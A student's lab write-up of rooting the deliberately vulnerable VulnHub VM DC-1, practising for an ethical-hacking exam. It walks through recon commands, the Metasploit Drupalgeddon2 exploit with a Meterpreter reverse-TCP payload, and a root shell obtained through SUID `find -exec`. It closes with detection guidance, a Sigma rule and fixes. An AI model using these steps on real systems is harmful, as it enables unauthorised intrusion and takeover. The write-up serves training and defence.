---
title: "DC-1: Drupalgeddon2 to Root via SUID find"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1595.002, T1190, T1548.001]
tools: [Nmap, Nikto, CMSeeK, Metasploit, Python]
tags: [vulnhub, boot2root, drupal, suid, privilege-escalation]
---

# DC-1: Drupalgeddon2 to Root via SUID find

## Objective

Compromise DC-1 (VulnHub), a deliberately vulnerable VM, from host discovery through to root, as practice for my Ethical Hacking module's practical exam.

## Environment

- Attacker: Kali Linux, 192.168.56.102 on the VirtualBox host-only network. The first screenshot also shows a second adapter on VirtualBox's NAT network (10.0.2.15).
- Target: DC-1 (VulnHub), 192.168.56.113, found with `nmap -sn`

## What I did

1. Confirmed my attacker IP with `ifconfig -a`: `eth1` on `192.168.56.102`.
2. Swept the host-only network for live hosts: `nmap -sn 192.168.56.0/24`. Apart from the host machine (`.1`) and `.100` (the address VirtualBox gives its own DHCP server by default), it found `192.168.56.113`, the target.
3. Scanned all ports and service versions on the target: `nmap -sV -p- -T5 192.168.56.113`. Four ports were open: OpenSSH 6.0p1 (22), Apache httpd 2.2.22 (80), rpcbind (111) and an RPC status service (48917).
4. Opened the site on port 80 in a browser: a Drupal front page with a login form and no content yet.
5. Ran `nikto -h http://192.168.56.113` to fingerprint the CMS further. It flagged several Drupal paths listed in `robots.txt` but didn't return a version number.
6. Checked the page source and found the generator meta tag: `<meta name="Generator" content="Drupal 7 (http://drupal.org)" />`.
7. Confirmed it with CMSeeK: `cmseek -u http://192.168.56.113`, which identified Drupal 7.
8. Drupal 7 has a well-known unauthenticated RCE, Drupalgeddon2 (SA-CORE-2018-002), so I started `msfconsole`.
9. Searched for the module: `search drupalgeddon`.
10. Selected `exploit/unix/webapp/drupal_drupalgeddon2` with `use 0` and reviewed its options: `RHOSTS`, `RPORT` (80), `TARGETURI` (`/`) and the default payload, `php/meterpreter/reverse_tcp`.
11. Set the target: `set rhosts 192.168.56.113`.
12. Set my listener address and ran it: `set lhost 192.168.56.102`, then `run`. Metasploit couldn't confirm that the target was vulnerable ("could not be validated. Detected version 7"), but the exploit still landed and a Meterpreter session opened from `192.168.56.113:54874`.
13. Tried to upgrade to an interactive terminal with `python -c 'import pty; pty.spawn("/bin/bash")'`. The first try failed because I typed it at the Meterpreter prompt (see Mistakes and corrections). Run in a system shell, it gave the `www-data@DC-1` prompt used in the next steps.
14. Looked for SUID privilege-escalation paths: `find / -perm -u=s -type f 2>/dev/null`. Among the expected system binaries (`/bin/su`, `/usr/bin/passwd` and so on), `/usr/bin/find` had the SUID bit set, which is the way in.
15. Created a throwaway file to use with `find`: `touch suid-bait`, then `find suid-bait -exec "whoami" \;`, which returned `root` and confirmed that the escalation path worked.
16. Used the same technique to get an interactive root shell: `find suid-bait -exec "/bin/sh" \;`, then confirmed it with `whoami`, which returned `root`.
17. Read the target flag with `cat /root/thefinalflag.txt`, which returned the VM's completion message.

## What I found

- Drupal 7 was vulnerable to Drupalgeddon2 (CVE-2018-7600), an unauthenticated remote code execution flaw in Drupal's Form API.
- `/usr/bin/find` had been left with the SUID bit set. Any local user, including the web server account (`www-data`), could run commands as root through `find`'s `-exec` option.
- Nothing I met stood between the web compromise and full root: no web application firewall and no restriction on `find`.

## How I found it

1. Attacker IP addresses from `ifconfig -a`

   ![Attacker IP addresses from ifconfig -a](images/dc1/1.png)

2. `nmap -sn` sweep of the host-only network

   ![nmap -sn sweep of the host-only network](images/dc1/2.png)

3. Full port and version scan of 192.168.56.113

   ![Full port and version scan of 192.168.56.113](images/dc1/3.png)

4. Drupal front page with a login form

   ![Drupal front page with a login form](images/dc1/4.png)

5. Nikto output listing Drupal paths from `robots.txt`

   ![Nikto output listing Drupal paths from robots.txt](images/dc1/5.png)

6. Generator meta tag showing Drupal 7 in the page source

   ![Generator meta tag showing Drupal 7 in the page source](images/dc1/6.png)

7. CMSeeK identifying Drupal 7

   ![CMSeeK identifying Drupal 7](images/dc1/7.png)

8. Metasploit console after starting `msfconsole`

   ![Metasploit console after starting msfconsole](images/dc1/9.png)

9. `search drupalgeddon` results in Metasploit

   ![search drupalgeddon results in Metasploit](images/dc1/8.png)

10. Drupalgeddon2 module options

    ![Drupalgeddon2 module options](images/dc1/10.png)

11. `set rhosts` to the target

    ![set rhosts to the target](images/dc1/11.png)

12. Exploit run and Meterpreter session opened

    ![Exploit run and Meterpreter session opened](images/dc1/12.png)

13. The Python command failing at the Meterpreter prompt

    ![The Python command failing at the Meterpreter prompt](images/dc1/13.png)

14. SUID binaries on DC-1, including `/usr/bin/find`

    ![SUID binaries on DC-1, including /usr/bin/find](images/dc1/14.png)

15. No screenshot for this step: `find suid-bait -exec "whoami" \;` returned `root`

16. Root shell through `find`, confirmed with `whoami`

    ![Root shell through find, confirmed with whoami](images/dc1/16.png)

17. Contents of `thefinalflag.txt`

    ![Contents of thefinalflag.txt](images/dc1/17.png)

## Mistakes and corrections

- **Python at the wrong prompt.** I typed the `python -c ...` command at the `meterpreter >` prompt and got `Unknown command: python`. Meterpreter has its own command set, so an operating-system command has to run inside a system shell on the target.

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | Nmap host sweep and full port and version scan |
| Reconnaissance | [T1595.002 Active Scanning: Vulnerability Scanning](https://attack.mitre.org/techniques/T1595/002/) | Nikto and CMSeeK against the website |
| Initial Access | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) | Drupalgeddon2 (CVE-2018-7600) |
| Privilege Escalation | [T1548.001 Abuse Elevation Control Mechanism: Setuid and Setgid](https://attack.mitre.org/techniques/T1548/001/) | SUID `find` used to run commands as root |

## Detection

- **Web layer:** Drupalgeddon2 sends its payload as crafted parameters in a POST to a Drupal form endpoint, using render-array keys such as `#markup` and `#post_render`. A WAF rule or a log review for parameter names that start with `#` on Drupal endpoints catches this class of attack, not just this CVE. Standard access logs don't record POST bodies, so this needs a WAF or request logging.
- **Host layer:** the SUID `find` escalation leaves a clear trail: a `find` process that spawns a shell while the session belongs to the web server account.

Example Sigma rule. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Shell Spawned by the Find Utility
id: 96ff4318-1cfd-4e36-99fb-94caaa1eb845
status: experimental
description: Detects find spawning a shell, as in SUID or sudo abuse through its -exec option.
tags:
    - attack.privilege-escalation
    - attack.t1548.001
logsource:
    category: process_creation
    product: linux
detection:
    selection:
        ParentImage|endswith: '/find'
        Image|endswith:
            - '/sh'
            - '/bash'
            - '/dash'
        User:
            - 'root'
            - 'www-data'
    condition: selection
falsepositives:
    - Administrators or scheduled jobs that run find with -exec sh
level: medium
```

The rule lists both accounts because SUID changes the effective user, and some sensors record the real user (`www-data`) instead. It includes `dash` because `/bin/sh` is a link to `dash` on Debian and Ubuntu.

## Fix/remediation

- Update Drupal to a version with SA-CORE-2018-002 fixed (7.58 or later on the 7.x branch). Drupal 7 has since reached end of life, so the lasting fix is to move to a supported version.
- Remove the SUID bit from `/usr/bin/find` (`chmod u-s /usr/bin/find`). It has no reason to run as root for every user. If someone needs elevated searches, grant a narrow, audited `sudo` rule instead.
- Audit SUID and SGID files regularly against a known-good baseline: `find / -type f \( -perm -4000 -o -perm -2000 \) 2>/dev/null`. This kind of misconfiguration is invisible until someone looks for it.

## Tools used

Nmap, Nikto, CMSeeK, Metasploit Framework, Python (`pty` module) and GNU find.

---

[All EH practical exam prep labs](README.md) · [DC-2 →](lab-dc2.md)
